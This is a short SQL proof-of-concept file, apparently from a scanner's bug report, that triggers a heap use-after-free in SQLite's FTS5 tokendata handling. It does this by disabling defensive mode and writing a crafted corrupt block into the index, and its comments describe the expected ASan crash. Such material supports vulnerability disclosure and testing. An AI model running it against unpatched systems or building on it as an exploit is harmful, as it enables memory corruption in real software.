-- OSS-Scanner bug 03 (fix 16f67c7617, 2026-12-18, after 3.55.0): fts5 tokendata=1,
-- fts5IterSetOutputsTokendata merges the position list of a form already at EOF (freed leaf).
-- Run in-memory with 3.53.0 exact ASan:
--   sqlite3_353_exact_asan :memory: < pocs/04_fts5_bug03_tokendata_uaf.sql
-- Expected on 3.53.0: ASan heap-use-after-free READ of size 1 in sqlite3Fts5PoslistNext64,
--   38 bytes inside a freed 120-byte region (fts5IterSetOutputsTokendata).
.dbconfig defensive off
CREATE VIRTUAL TABLE t USING fts5(x, tokendata=1);
INSERT INTO t(rowid,x) VALUES
  (1,'a'),(2,'a'),(10,'a'),(11,'a'),(1000,'a'),(1001,'a'),(1002,'a');
UPDATE t_content SET c0='w w w w w w w w w w w w' WHERE rowid=1;
UPDATE t_data SET block=unhex(
  '0000004c04306100780a0202fffffffffffffffff71003030303030303030301'
  || '7987680202fffffffffffffffc19020203017a87680203fffffffffffffffc19'
  || '020301100202020202020202041a12'
) WHERE id=137438953473;
SELECT rowid, highlight(t,0,'[',']') FROM t WHERE t MATCH 'a';
